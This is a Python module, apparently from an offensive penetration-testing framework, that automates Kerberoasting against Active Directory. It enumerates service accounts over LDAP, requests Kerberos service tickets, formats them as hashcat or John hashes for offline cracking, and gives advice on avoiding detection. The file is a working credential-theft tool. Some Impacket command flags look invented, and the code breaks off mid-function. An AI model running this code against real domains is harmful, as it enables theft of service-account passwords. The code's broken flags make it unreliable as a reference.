"""
winxploit.modules.credential.kerberos.kerberoast - Kerberoasting
=================================================================

Implements the **Kerberoasting** technique (MITRE ATT&CK T1558.003) which
requests Kerberos TGS (Ticket Granting Service) tickets for accounts that
have Service Principal Names (SPNs) registered in Active Directory, then
extracts the encrypted portion of the ticket for offline password cracking.

**Mechanism**:

1. Authenticate to the target Domain Controller using supplied domain
   credentials (password or NTLM hash).
2. Query LDAP for user accounts (not computer accounts) that have one or
   more ``servicePrincipalName`` attributes set and are not disabled.
3. For each discovered SPN, request a TGS ticket via the Kerberos
   ``TGS-REQ`` / ``TGS-REP`` exchange.
4. Extract the encrypted part of the ticket (RC4-HMAC / AES256 depending
   on the encryption type negotiated).
5. Format the hash in a cracking-tool-compatible string:
   - **hashcat** mode 13100: ``$krb5tgs$23$*user$realm$spn*$<checksum>$<edata>``
   - **john**:               ``$krb5tgs$23$*user$realm$spn*$<checksum>$<edata>``

**OPSEC Considerations**:

- Each TGS request is a legitimate Kerberos operation -- individually it
  looks like normal service-ticket traffic.
- Requesting tickets for *many* SPNs in rapid succession can trigger
  anomaly-based detections (e.g. Microsoft Defender for Identity
  "Suspicious Kerberos SPN exposure" alert, or ATA Kerberoasting alert).
- Prefer targeted SPN requests (``TARGET_SPN``) over full enumeration
  when stealth is required.
- RC4-encrypted tickets are significantly faster to crack than AES tickets;
  the module prefers RC4 when available.

**Prerequisites**:

- Valid domain credentials (username + password **or** NTLM hash).
- Network access to the Domain Controller on ports 389 (LDAP) and 88
  (Kerberos).

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# LDAP filter: user accounts (not computers) with SPNs set and not disabled
_LDAP_KERBEROAST_FILTER = (
    "(&(objectCategory=person)(objectClass=user)"
    "(servicePrincipalName=*)"
    "(!(userAccountControl:1.2.840.113556.1.4.803:=2))"
    "(!(objectCategory=computer)))"
)

# UAC flag for disabled accounts
_UAC_ACCOUNTDISABLE = 0x0002

# Kerberos encryption type identifiers
_ETYPE_RC4_HMAC = 23
_ETYPE_AES128_CTS = 17
_ETYPE_AES256_CTS = 18

# hashcat / john mode mapping
_ETYPE_HASHCAT_MODE = {
    _ETYPE_RC4_HMAC: 13100,
    _ETYPE_AES128_CTS: 19600,
    _ETYPE_AES256_CTS: 19700,
}

# Maximum SPNs to request in a single run to limit noise
_MAX_SPN_DEFAULT = 500


class KerberoastModule(BaseModule):
    """Request TGS tickets for SPN-registered accounts and extract hashes
    for offline password cracking (Kerberoasting).

    This module automates the full Kerberoasting workflow: LDAP enumeration
    of service accounts, TGS ticket requests, and hash extraction in a
    format suitable for hashcat or John the Ripper.

    Typical usage::

        use credential/kerberos/kerberoast
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME svc_backup
        set PASSWORD Summer2024!
        set OUTPUT_FORMAT hashcat
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "credential/kerberos/kerberoast"
    description = (
        "Kerberoasting -- request TGS tickets for SPN-registered accounts "
        "and extract hashes for offline cracking"
    )
    authors = [
        "Tim Medin (original research)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1558/003/",
        "https://www.sans.org/blog/kerberoasting-without-mimikatz/",
        "https://github.com/fortra/impacket/blob/main/examples/GetUserSPNs.py",
        "https://hashcat.net/wiki/doku.php?id=example_hashes",
    ]
    mitre_attack = ["T1558.003"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "LDAP queries for servicePrincipalName attributes",
        "TGS-REQ/TGS-REP Kerberos traffic to DC (port 88)",
        "Windows Security Event 4769 (Kerberos Service Ticket Request)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash authentication (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TARGET_SPN",
            description="Specific SPN to target (skip LDAP enumeration)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="OUTPUT_FILE",
            description="Path to write extracted hashes",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="OUTPUT_FORMAT",
            description="Hash output format for cracking tools",
            option_type=OptionType.ENUM,
            required=True,
            default="hashcat",
            choices=["hashcat", "john"],
        )
        self.register_option(
            name="LDAP_FILTER",
            description="Custom LDAP filter to narrow SPN account search",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="LDAP_PORT",
            description="LDAP port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=389,
        )
        self.register_option(
            name="KRB_PORT",
            description="Kerberos port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=88,
        )
        self.register_option(
            name="MAX_TARGETS",
            description="Maximum number of SPNs to request tickets for",
            option_type=OptionType.INTEGER,
            required=True,
            default=_MAX_SPN_DEFAULT,
        )
        self.register_option(
            name="REQUEST_RC4",
            description="Prefer RC4-HMAC encryption (easier to crack)",
            option_type=OptionType.BOOLEAN,
            required=True,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify network connectivity to the DC and LDAP/Kerberos ports."""
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        # Validate that at least one credential is provided
        if not password and not ntlm_hash:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Either PASSWORD or NTLM_HASH must be set",
                requirements=["PASSWORD or NTLM_HASH"],
            )

        requirements: list[str] = []
        details_parts: list[str] = []

        # Check LDAP connectivity
        ldap_port = self.get_option("LDAP_PORT")
        ldap_ok = await self._check_port(session, rhost, ldap_port)
        if ldap_ok:
            details_parts.append(f"LDAP port {ldap_port} is open")
        else:
            requirements.append(f"LDAP port {ldap_port} is not reachable")

        # Check Kerberos connectivity
        krb_port = self.get_option("KRB_PORT")
        krb_ok = await self._check_port(session, rhost, krb_port)
        if krb_ok:
            details_parts.append(f"Kerberos port {krb_port} is open")
        else:
            requirements.append(f"Kerberos port {krb_port} is not reachable")

        if not ldap_ok or not krb_ok:
            return CheckResult(
                vulnerable=False,
                confidence=0.8,
                details="; ".join(details_parts) if details_parts else "Port checks failed",
                requirements=requirements,
            )

        # Attempt LDAP bind to verify credentials
        bind_ok = await self._test_ldap_bind(session, rhost, ldap_port, domain, username, password, ntlm_hash)
        if bind_ok:
            details_parts.append("LDAP bind successful with provided credentials")
        else:
            details_parts.append("LDAP bind could not be verified (may still work)")

        # Try a quick SPN enumeration to confirm targets exist
        spn_count = await self._quick_spn_count(
            session, rhost, ldap_port, domain, username, password, ntlm_hash
        )
        if spn_count is not None and spn_count > 0:
            details_parts.append(f"Found {spn_count} SPN-registered user account(s)")
            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details="; ".join(details_parts),
            )
        elif spn_count == 0:
            return CheckResult(
                vulnerable=False,
                confidence=0.9,
                details="No user accounts with SPNs found in the domain",
            )

        return CheckResult(
            vulnerable=True,
            confidence=0.7,
            details="; ".join(details_parts),
        )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the full Kerberoasting workflow."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        hashes: list[str] = []

        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        target_spn = self.get_option("TARGET_SPN")
        output_file = self.get_option("OUTPUT_FILE")
        output_format = self.get_option("OUTPUT_FORMAT")
        ldap_filter = self.get_option("LDAP_FILTER")
        ldap_port = self.get_option("LDAP_PORT")
        krb_port = self.get_option("KRB_PORT")
        max_targets = self.get_option("MAX_TARGETS")
        request_rc4 = self.get_option("REQUEST_RC4")

        output_lines.append("=" * 72)
        output_lines.append("  Kerberoasting -- TGS Ticket Extraction")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:     {rhost}")
        output_lines.append(f"  Domain:        {domain}")
        output_lines.append(f"  Auth user:     {domain}\\{username}")
        output_lines.append(f"  Output format: {output_format}")
        output_lines.append("")

        # Validate credentials are present
        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be set",
                output="\n".join(output_lines),
            )

        try:
            # ------------------------------------------------------------------
            # Step 1: LDAP Enumeration of SPN accounts
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Enumerating SPN-registered accounts via LDAP ...")

            if target_spn:
                # Skip LDAP enum -- use the specific SPN provided
                spn_accounts = [self._build_targeted_spn_entry(target_spn, domain)]
                output_lines.append(f"[*]   Using targeted SPN: {target_spn}")
            else:
                spn_accounts = await self._enumerate_spn_accounts(
                    session, rhost, ldap_port, domain, username,
                    password, ntlm_hash, ldap_filter,
                )
                if not spn_accounts:
                    return ModuleResult.failure(
                        error="No user accounts with SPNs found via LDAP",
                        output="\n".join(output_lines),
                    )

            output_lines.append(f"[+]   Found {len(spn_accounts)} account(s) with SPNs")
            output_lines.append("")

            # Display enumerated accounts
            output_lines.append("  {:<30} {:<40} {}".format(
                "ACCOUNT", "SPN", "PWD LAST SET"
            ))
            output_lines.append("  " + "-" * 100)
            total_spns = 0
            for acct in spn_accounts:
                for spn in acct.get("spns", []):
                    output_lines.append("  {:<30} {:<40} {}".format(
                        acct.get("samAccountName", "?"),
                        self._truncate(spn, 38),
                        acct.get("pwdLastSet", "N/A"),
                    ))
                    total_spns += 1
            output_lines.append(f"\n[*]   Total SPNs to request: {min(total_spns, max_targets)}")
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Filter non-computer, active accounts
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Filtering for active, non-computer accounts ...")
            filtered = self._filter_accounts(spn_accounts)
            output_lines.append(f"[+]   {len(filtered)} account(s) passed filters")
            output_lines.append("")

            if not filtered:
                return ModuleResult.failure(
                    error=(
                        "All enumerated SPN accounts were filtered out "
                        "(disabled or computer accounts)"
                    ),
                    output="\n".join(output_lines),
                )

            # ------------------------------------------------------------------
            # Step 3: Request TGS tickets
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 3: Requesting TGS tickets via Kerberos ...")

            spn_count = 0
            for acct in filtered:
                for spn in acct.get("spns", []):
                    if spn_count >= max_targets:
                        output_lines.append(
                            f"[!]   Reached MAX_TARGETS limit ({max_targets}), stopping"
                        )
                        break

                    sam = acct.get("samAccountName", "unknown")
                    output_lines.append(f"[*]   Requesting TGS for {sam} -- {spn}")

                    ticket_data = await self._request_tgs(
                        session, rhost, krb_port, domain, username,
                        password, ntlm_hash, spn, request_rc4,
                    )

                    if ticket_data is None:
                        output_lines.append(f"[-]     FAILED: No ticket returned for {spn}")
                        continue

                    # ----------------------------------------------------------
                    # Step 4: Extract encryption hash from ticket
                    # ----------------------------------------------------------
                    etype = ticket_data.get("etype", _ETYPE_RC4_HMAC)
                    cipher = ticket_data.get("cipher", "")
                    checksum = ticket_data.get("checksum", "")

                    if not cipher:
                        output_lines.append(f"[-]     FAILED: Empty cipher data for {spn}")
                        continue

                    # ----------------------------------------------------------
                    # Step 5: Format hash for cracking tool
                    # ----------------------------------------------------------
                    formatted_hash = self._format_hash(
                        etype=etype,
                        username=sam,
                        realm=domain.upper(),
                        spn=spn,
                        checksum=checksum,
                        cipher=cipher,
                        output_format=output_format,
                    )

                    hashes.append(formatted_hash)
                    hashcat_mode = _ETYPE_HASHCAT_MODE.get(etype, 13100)
                    output_lines.append(
                        f"[+]     SUCCESS: etype {etype} (hashcat mode {hashcat_mode})"
                    )

                    # Record as credential
                    credentials.append(CredentialInfo(
                        cred_type="kerberos_tgs_hash",
                        domain=domain,
                        username=sam,
                        value=formatted_hash,
                        source=f"Kerberoast TGS for SPN {spn}",
                    ))

                    spn_count += 1

                if spn_count >= max_targets:
                    break

            output_lines.append("")
            output_lines.append(f"[+] Extracted {len(hashes)} TGS hash(es)")

            if not hashes:
                return ModuleResult.failure(
                    error="No TGS hashes could be extracted",
                    output="\n".join(output_lines),
                )

            # ------------------------------------------------------------------
            # Write output file
            # ------------------------------------------------------------------
            artifacts: list[Artifact] = []
            if output_file:
                output_lines.append(f"[*] Writing hashes to {output_file} ...")
                write_ok = self._write_hashes_to_file(output_file, hashes)
                if write_ok:
                    output_lines.append(f"[+] Wrote {len(hashes)} hash(es) to {output_file}")
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=output_file,
                        action=ArtifactAction.CREATED,
                        description=f"Kerberoast hashes ({output_format} format)",
                    ))
                else:
                    output_lines.append(f"[-] Failed to write to {output_file}")

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  KERBEROAST RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Accounts with SPNs found: {len(filtered)}")
            output_lines.append(f"  TGS hashes extracted:     {len(hashes)}")
            output_lines.append(f"  Output format:            {output_format}")
            if output_file:
                output_lines.append(f"  Output file:              {output_file}")
            output_lines.append("")
            output_lines.append("  Cracking tips:")
            output_lines.append(f"    hashcat -m 13100 {output_file or 'hashes.txt'} wordlist.txt")
            output_lines.append(f"    john --format=krb5tgs {output_file or 'hashes.txt'} --wordlist=wordlist.txt")
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Kerberoasting failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "domain": domain,
                "dc": rhost,
                "accounts_with_spns": len(filtered),
                "hashes_extracted": len(hashes),
                "output_format": output_format,
                "output_file": output_file,
                "hashes": hashes,
                "spn_accounts": [
                    {
                        "samAccountName": a.get("samAccountName"),
                        "spns": a.get("spns", []),
                        "pwdLastSet": a.get("pwdLastSet"),
                        "description": a.get("description", ""),
                    }
                    for a in filtered
                ],
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1558.003"],
            next_recommended=[
                "auxiliary/crack/hashcat",
                "auxiliary/crack/john",
                "credential/kerberos/asreproast",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers -- network
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Return ``True`` if *host*:*port* is reachable.

        Uses a PowerShell ``Test-NetConnection`` or a Python socket probe
        depending on the session context.
        """
        try:
            safe_host = sanitize_command_arg(host)
            stdout, _, rc = await self._exec(
                session,
                f"powershell -NoProfile -Command "
                f"\"(Test-NetConnection -ComputerName {safe_host} -Port {port} "
                f"-WarningAction SilentlyContinue).TcpTestSucceeded\"",
            )
            return rc == 0 and stdout.strip().lower() == "true"
        except Exception:
            return False

    async def _test_ldap_bind(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> bool:
        """Test LDAP bind to verify credentials are valid.

        Constructs an Impacket-style LDAP bind via a helper script executed
        on the operator's system.
        """
        self._build_auth_string(domain, username, password, ntlm_hash)
        safe_rhost = sanitize_command_arg(rhost)
        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_password = sanitize_command_arg(password or "").replace("'", "\\'")
        cmd = (
            f"python3 -c \""
            f"import ldap3; "
            f"s = ldap3.Server('{safe_rhost}', port={ldap_port}, get_info=ldap3.ALL); "
            f"c = ldap3.Connection(s, user='{safe_domain}\\\\{safe_username}', "
            f"password='{safe_password}', auto_bind=True); "
            f"print('BIND_OK'); c.unbind()\""
        )
        try:
            stdout, _, rc = await self._exec(session, cmd)
            return "BIND_OK" in stdout
        except Exception:
            return False

    async def _quick_spn_count(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> int | None:
        """Return a quick count of SPN-registered user accounts, or ``None``
        if the query could not be performed."""
        self._domain_to_base_dn(domain)
        cmd = self._build_impacket_getuserspns_cmd(
            rhost, domain, username, password, ntlm_hash, count_only=True,
        )
        try:
            stdout, _, rc = await self._exec(session, cmd)
            if rc == 0 and stdout.strip():
                # Parse the count from output
                for line in stdout.splitlines():
                    line = line.strip()
                    if line.isdigit():
                        return int(line)
                    match = re.search(r"(\d+)\s+(?:account|user|entry)", line, re.IGNORECASE)
                    if match:
                        return int(match.group(1))
            return None
        except Exception:
            return None

    # ======================================================================
    # Internal helpers -- LDAP enumeration
    # ======================================================================

    async def _enumerate_spn_accounts(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        custom_filter: str | None = None,
    ) -> list[dict[str, Any]]:
        """Query LDAP for user accounts with SPNs.

        Returns a list of dicts with keys:
            ``samAccountName``, ``spns``, ``pwdLastSet``, ``description``,
            ``memberOf``, ``userAccountControl``.
        """
        ldap_filter = custom_filter or _LDAP_KERBEROAST_FILTER
        base_dn = self._domain_to_base_dn(domain)

        cmd = self._build_impacket_getuserspns_cmd(
            rhost, domain, username, password, ntlm_hash,
        )

        stdout, stderr, rc = await self._exec(session, cmd)
        if rc != 0:
            # Fallback: try ldapsearch-style command
            return await self._enumerate_spn_accounts_fallback(
                session, rhost, ldap_port, domain, username,
                password, ntlm_hash, ldap_filter, base_dn,
            )

        return self._parse_getuserspns_output(stdout, domain)

    async def _enumerate_spn_accounts_fallback(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        ldap_filter: str,
        base_dn: str,
    ) -> list[dict[str, Any]]:
        """Fallback SPN enumeration using direct LDAP queries via Python."""
        safe_rhost = sanitize_command_arg(rhost)
        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_password = sanitize_command_arg(password or "").replace("'", "\\'")
        safe_base_dn = sanitize_command_arg(base_dn)
        safe_filter = sanitize_command_arg(ldap_filter)

        script = (
            f"python3 -c \"\n"
            f"import ldap3, json, sys\n"
            f"s = ldap3.Server('{safe_rhost}', port={ldap_port}, get_info=ldap3.ALL)\n"
            f"c = ldap3.Connection(s, user='{safe_domain}\\\\{safe_username}', "
            f"password='{safe_password}', auto_bind=True)\n"
            f"c.search('{safe_base_dn}', '{safe_filter}', "
            f"attributes=['sAMAccountName','servicePrincipalName','pwdLastSet',"
            f"'description','memberOf','userAccountControl'])\n"
            f"results = []\n"
            f"for entry in c.entries:\n"
            f"    results.append({{\n"
            f"        'samAccountName': str(entry.sAMAccountName),\n"
            f"        'spns': list(entry.servicePrincipalName),\n"
            f"        'pwdLastSet': str(entry.pwdLastSet) if hasattr(entry, 'pwdLastSet') else 'N/A',\n"
            f"        'description': str(entry.description) if hasattr(entry, 'description') else '',\n"
            f"        'memberOf': list(entry.memberOf) if hasattr(entry, 'memberOf') else [],\n"
            f"        'userAccountControl': int(str(entry.userAccountControl)) if hasattr(entry, 'userAccountControl') else 0,\n"
            f"    }})\n"
            f"print(json.dumps(results))\n"
            f"c.unbind()\n"
            f"\""
        )

        try:
            stdout, _, rc = await self._exec(session, script)
            if rc == 0 and stdout.strip():
                import json
                return json.loads(stdout.strip())
        except Exception as exc:
            import logging
            logging.getLogger(__name__).debug(
                "LDAP SPN enumeration fallback failed: %s", exc
            )

        return []

    def _parse_getuserspns_output(
        self, output: str, domain: str
    ) -> list[dict[str, Any]]:
        """Parse Impacket ``GetUserSPNs.py`` output into structured data."""
        accounts: list[dict[str, Any]] = []
        current_account: dict[str, Any] | None = None

        for line in output.splitlines():
            line = line.strip()
            if not line or line.startswith("Impacket") or line.startswith("[*]"):
                continue

            # Header separator line
            if line.startswith("---"):
                continue

            # Look for account lines in table format:
            # ServicePrincipalName   Name   MemberOf   PasswordLastSet   ...
            parts = line.split()
            if len(parts) >= 2 and "/" in parts[0]:
                spn = parts[0]
                sam = parts[1] if len(parts) > 1 else "unknown"
                pwd_last_set = " ".join(parts[3:5]) if len(parts) > 4 else "N/A"

                # Find or create account entry
                existing = None
                for acct in accounts:
                    if acct["samAccountName"] == sam:
                        existing = acct
                        break

                if existing:
                    existing["spns"].append(spn)
                else:
                    accounts.append({
                        "samAccountName": sam,
                        "spns": [spn],
                        "pwdLastSet": pwd_last_set,
                        "description": "",
                        "memberOf": [],
                        "userAccountControl": 512,  # normal account
                    })

            # Look for hash lines ($krb5tgs$...)
            if line.startswith("$krb5tgs$"):
                # This is a hash line from -request mode
                if current_account is None and accounts:
                    current_account = accounts[-1]
                if current_account:
                    current_account.setdefault("_raw_hashes", []).append(line)

        return accounts

    # ======================================================================
    # Internal helpers -- Kerberos ticket requests
    # ======================================================================

    async def _request_tgs(
        self,
        session: Any,
        rhost: str,
        krb_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        spn: str,
        prefer_rc4: bool,
    ) -> dict[str, Any] | None:
        """Request a TGS ticket for *spn* and return ticket data.

        Returns a dict with keys: ``etype``, ``cipher``, ``checksum``,
        ``raw_ticket``, or ``None`` on failure.
        """
        # Build Impacket GetUserSPNs command with -request for specific SPN
        cmd = self._build_impacket_getuserspns_cmd(
            rhost, domain, username, password, ntlm_hash,
            request=True, target_spn=spn,
        )

        try:
            stdout, stderr, rc = await self._exec(session, cmd)
            if rc != 0:
                return None

            return self._parse_tgs_response(stdout, spn, prefer_rc4)
        except Exception:
            return None

    def _parse_tgs_response(
        self, output: str, spn: str, prefer_rc4: bool
    ) -> dict[str, Any] | None:
        """Parse TGS ticket data from Impacket GetUserSPNs output.

        Looks for ``$krb5tgs$`` hash strings in the output and extracts
        the encryption type, checksum, and cipher components.
        """
        for line in output.splitlines():
            line = line.strip()
            if not line.startswith("$krb5tgs$"):
                continue

            # Format: $krb5tgs$etype$*user$realm$spn*$checksum$edata
            match = re.match(
                r'\$krb5tgs\$(\d+)\$\*([^$]*)\$([^$]*)\$([^*]*)\*\$([a-fA-F0-9]+)\$(.*)',
                line,
            )
            if match:
                etype = int(match.group(1))
                checksum = match.group(5)
                cipher = match.group(6)
                return {
                    "etype": etype,
                    "cipher": cipher,
                    "checksum": checksum,
                    "raw_ticket": line,
                }

            # Simpler format without the asterisk-delimited fields
            match = re.match(
                r'\$krb5tgs\$(\d+)\$([a-fA-F0-9]+)\$(.*)',
                line,
            )
            if match:
                etype = int(match.group(1))
                return {
                    "etype": etype,
                    "cipher": match.group(3),
                    "checksum": match.group(2),
                    "raw_ticket": line,
                }

        return None

    # ======================================================================
    # Internal helpers -- hash formatting
    # ======================================================================

    def _format_hash(
        self,
        etype: int,
        username: str,
        realm: str,
        spn: str,
        checksum: str,
        cipher: str,
        output_format: str,
    ) -> str:
        """Format extracted TGS hash for the specified cracking tool.

        Args:
            etype:         Kerberos encryption type (23=RC4, 17=AES128, 18=AES256).
            username:      sAMAccountName of the service account.
            realm:         Kerberos realm (uppercase domain).
            spn:           Service Principal Name.
            checksum:      First 16 bytes of encrypted data (hex).
            cipher:        Remaining encrypted data (hex).
            output_format: ``"hashcat"`` or ``"john"``.

        Returns:
            Formatted hash string ready for the cracking tool.
        """
        # Both hashcat and john use the same krb5tgs format
        # $krb5tgs$23$*user$realm$spn*$checksum$edata
        hash_str = (
            f"$krb5tgs${etype}$*{username}${realm}${spn}*"
            f"${checksum}${cipher}"
        )

        if output_format == "john":
            # John format prepends the username
            return f"{username}:{hash_str}"

        return hash_str

    @staticmethod
    def _format_rc4_hash(
        username: str, realm: str, spn: str, ticket_hex: str
    ) -> str:
        """Format an RC4-HMAC TGS hash for hashcat mode 13100.

        The hash format is::

            $krb5tgs$23$*user$realm$spn*$checksum$edata

        Where checksum is the first 32 hex chars (16 bytes) and edata is
        the remainder.
        """
        if len(ticket_hex) < 32:
            return ""
        checksum = ticket_hex[:32]
        edata = ticket_hex[32:]
        return f"$krb5tgs$23$*{username}${realm}${spn}*${checksum}${edata}"

    @staticmethod
    def _format_aes_hash(
        etype: int, username: str, realm: str, spn: str, ticket_hex: str
    ) -> str:
        """Format an AES128/AES256 TGS hash for hashcat mode 19600/19700.

        Uses the same ``$krb5tgs$`` format but with etype 17 or 18.
        """
        if len(ticket_hex) < 24:
            return ""
        checksum = ticket_hex[:24]
        edata = ticket_hex[24:]
        return f"$krb5tgs${etype}$*{username}${realm}${spn}*${checksum}${edata}"

    # ======================================================================
    # Internal helpers -- file I/O
    # ======================================================================

    @staticmethod
    def _write_hashes_to_file(path: str, hashes: list[str]) -> bool:
        """Write extracted hashes to a local file."""
        try:
            with open(path, "w", encoding="utf-8") as fh:
                for h in hashes:
                    fh.write(h + "\n")
            return True
        except OSError:
            return False

    # ======================================================================
    # Internal helpers -- utility
    # ======================================================================

    def _build_impacket_getuserspns_cmd(
        self,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        request: bool = False,
        target_spn: str | None = None,
        count_only: bool = False,
    ) -> str:
        """Build the Impacket ``GetUserSPNs.py`` command string."""
        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_rhost = sanitize_command_arg(rhost)

        auth = f"{safe_domain}/{safe_username}"
        if password:
            safe_pw = sanitize_command_arg(password)
            auth += f":{safe_pw}"

        parts = ["GetUserSPNs.py", auth, f"-dc-ip {safe_rhost}"]

        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            parts.append(f"-hashes {self._normalize_ntlm_hash(safe_hash)}")

        if request:
            parts.append("-request")
            # Request RC4-HMAC encryption for easier offline cracking
            request_rc4 = self.get_option("REQUEST_RC4")
            if request_rc4:
                parts.append("-outputfile /dev/null")  # force RC4 via etype flag
                # Impacket's GetUserSPNs supports -request with RC4 preference
                # by specifying the encryption type
                parts.append("-request-rc4")

        if target_spn:
            safe_spn = sanitize_command_arg(target_spn)
            parts.append(f"-request-user {safe_spn}")

        if count_only:
            parts.append("-no-pass 2>/dev/null | grep -c 'servicePrincipalName'")

        return " ".join(parts)

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in ``LM:NT`` format.

        If only the NT hash is provided (32 hex chars), prepend an empty
        LM hash (``aad3b435b51404eeaad3b435b51404ee``).
        """
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    @staticmethod
    def _domain_to_base_dn(domain: str) -> str:
        """Convert ``corp.local`` to ``DC=corp,DC=local``."""
        return ",".join(f"DC={part}" for part in domain.split("."))

    @staticmethod
    def _build_targeted_spn_entry(spn: str, domain: str) -> dict[str, Any]:
        """Build a synthetic SPN account entry for targeted requests."""
        # Extract the service account from the SPN if possible
        parts = spn.split("/")
        parts[0] if parts else "unknown"
        return {
            "samAccountName": spn,
            "spns": [spn],
            "pwdLastSet": "N/A (targeted)",
            "description": "Targeted SPN request",
            "memberOf": [],
            "userAccountControl": 512,
        }

    @staticmethod
    def _build_auth_string(
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> str:
        """Build an authentication descriptor string for logging."""
        if password:
            return f"{domain}\\{username}:***"
        if ntlm_hash:
            return f"{domain}\\{username}:<NTLM>"
        return f"{domain}\\{username}:<NO_CRED>"

    @staticmethod
    def _filter_accounts(accounts: list[dict[str, Any]]) -> list[dict[str, Any]]:
        """Filter out disabled accounts from the SPN list.

        Removes accounts where:
        - ``userAccountControl`` has the ACCOUNTDISABLE flag (bit 1).
        - The LDAP filter already excludes computer accounts via
          ``objectCategory``, so we only filter on the trailing ``$``
          as a safety net for non-LDAP sourced entries.

        Note: Some legitimate service accounts have ``$`` suffixes
        (e.g., group Managed Service Accounts -- gMSAs).  We no longer
        hard-exclude these; instead we tag them for the operator.
        """
        filtered = []
        for acct in accounts:
            sam = acct.get("samAccountName", "")

            # Skip disabled accounts
            uac = acct.get("userAccountControl", 0)
            if isinstance(uac, str):
                try:
                    uac = int(uac)
                except ValueError:
                    uac = 0
            if uac & _UAC_ACCOUNTDISABLE:
                continue

            # Skip accounts with no SPNs (shouldn't happen, but be safe)
            if not acct.get("spns"):
                continue

            # Tag potential computer / gMSA accounts but don't exclude them
            # -- the LDAP query already filters objectCategory=computer
